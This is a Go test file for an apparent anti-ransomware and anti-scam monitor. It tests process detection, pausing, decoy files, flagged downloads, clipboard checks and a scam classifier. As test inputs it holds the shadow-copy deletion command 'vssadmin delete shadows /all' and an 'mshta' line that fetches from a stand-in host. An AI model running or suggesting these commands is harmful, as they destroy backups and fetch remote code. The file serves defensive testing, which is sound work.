package main

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"field/clip"
	"field/threat"
)

// A stand-in for an attack: this test program started again with words like an attack's, which it only sleeps through.
// It writes a number again and again, so that a pause shows.
func TestMain_standIn(t *testing.T) {
	out := os.Getenv("STANDIN_OUT")
	if out == "" {
		t.Skip("only as the stand-in")
	}
	for i := 0; i < 600; i++ {
		os.WriteFile(out, []byte(strings.Repeat("x", i)), 0o600)
		time.Sleep(50 * time.Millisecond)
	}
}

func TestWatchFindsAndPausesOnlyByThePress(t *testing.T) {
	was := apart
	apart = "-watch"
	wasDirs := decoyDirs
	dir := t.TempDir()
	decoyDirs = func() []string { return []string{dir} }
	os.Remove(decoyFile())
	t.Cleanup(func() {
		os.Remove(decoyFile())
		apart, decoyDirs, threats.Found, threats.paused = was, wasDirs, threat.Found{}, nil
	})
	threats.Found = threat.Found{}

	out := filepath.Join(dir, "count")
	c := exec.Command(os.Args[0], "-test.run=TestMain_standIn", "-test.count=1", "vssadmin delete shadows /all")
	c.Env = append(os.Environ(), "STANDIN_OUT="+out)
	if err := c.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { c.Process.Kill(); c.Wait() }()
	size := func() int64 {
		if i, err := os.Stat(out); err == nil {
			return i.Size()
		}
		return 0
	}
	grows := func() bool { a := size(); time.Sleep(700 * time.Millisecond); return size() != a }
	for i := 0; i < 100 && size() == 0; i++ {
		time.Sleep(100 * time.Millisecond)
	}

	// Wine can't give another program's command line, so here it is given; only real Windows shows that the reading works
	wasLine := lineOf
	defer func() { lineOf = wasLine }()
	lineOf = func(pid uint32) string {
		if pid == uint32(c.Process.Pid) {
			return strings.Join(c.Args, " ")
		}
		return ""
	}
	lookAtPrograms(map[[2]int64]bool{})
	var hit threat.Finding
	for _, n := range shownThreats().List {
		if n.PID == uint32(c.Process.Pid) {
			hit = n.Finding
		}
	}
	if hit.ID == "" {
		t.Fatal("not found:", shownThreats().List)
	}
	if !grows() {
		t.Fatal("finding it must not stop it")
	}
	q, run, err := pausePlan(nil, hit.ID)
	if err != nil || q.Yes != "Pause it" {
		t.Fatal(q, err)
	}
	if !grows() {
		t.Fatal("paused before the yes")
	}
	if err := run(); err != nil {
		t.Fatal(err)
	}
	time.Sleep(200 * time.Millisecond)
	if grows() {
		t.Error("it kept going while paused")
	}
	if putAway(hit.ID) == nil {
		t.Error("a paused program's line was thrown away")
	}
	_, run, err = resumePlan(nil, hit.ID)
	if err != nil {
		t.Fatal(err)
	}
	if err := run(); err != nil {
		t.Fatal(err)
	}
	if !grows() {
		t.Error("it did not carry on")
	}

	// a program that took its number is not the one that was meant
	if hold(uint32(c.Process.Pid), hit.Start+1, suspendProc) == nil {
		t.Error("held a program it was not told about")
	}

	// decoys, then a stand-in for ransomware that rewrites every file in a folder of its own
	_, run, err = decoysPlan(nil, "")
	if err != nil {
		t.Fatal(err)
	}
	if len(decoys()) != 0 {
		t.Fatal("planted before the yes")
	}
	if err := run(); err != nil {
		t.Fatal(err)
	}
	before := len(shownThreats().List)
	lookAtDecoys()
	if len(shownThreats().List) != before {
		t.Fatal("alarm with nothing changed")
	}
	for _, d := range decoys() {
		if err := os.Remove(d.Path); err != nil {
			t.Fatal(err)
		}
	}
	lookAtDecoys()
	if l := shownThreats().List; len(l) != before+1 || l[len(l)-1].Title != "Something is changing your files" {
		t.Error(l)
	}
}

func TestWatchReadsDownloadsAndWhatIsCopied(t *testing.T) {
	t.Cleanup(func() { threats.Found = threat.Found{} })
	threats.Found = threat.Found{}
	dir := t.TempDir()
	for _, n := range []string{"invoice.pdf.exe", "setup.exe"} {
		os.WriteFile(filepath.Join(dir, n), nil, 0o600)
	}
	lookAtDownloads(dir)
	before := clip.Count()
	if err := clip.Put(`mshta https://example.invalid/verify`, false); err != nil {
		t.Fatal(err)
	}
	if clip.Count() == before {
		t.Error("the copy was not counted")
	}
	text, ok := clip.Read()
	if !ok {
		t.Fatal("could not read what was copied")
	}
	copied(text)
	if l := warnings(); len(l) != 2 {
		t.Fatal(l)
	}
}

func TestTheSmallAICanNotClearAScam(t *testing.T) {
	was := askModel
	t.Cleanup(func() { askModel = was })
	askModel = func(context.Context, string) (string, error) { return `{"scam":false,"wants":"say hello"}`, nil }
	if v := new(hub).scam(context.Background(), "Send me gift cards right away"); v.Level != "scam" {
		t.Error(v)
	}
}
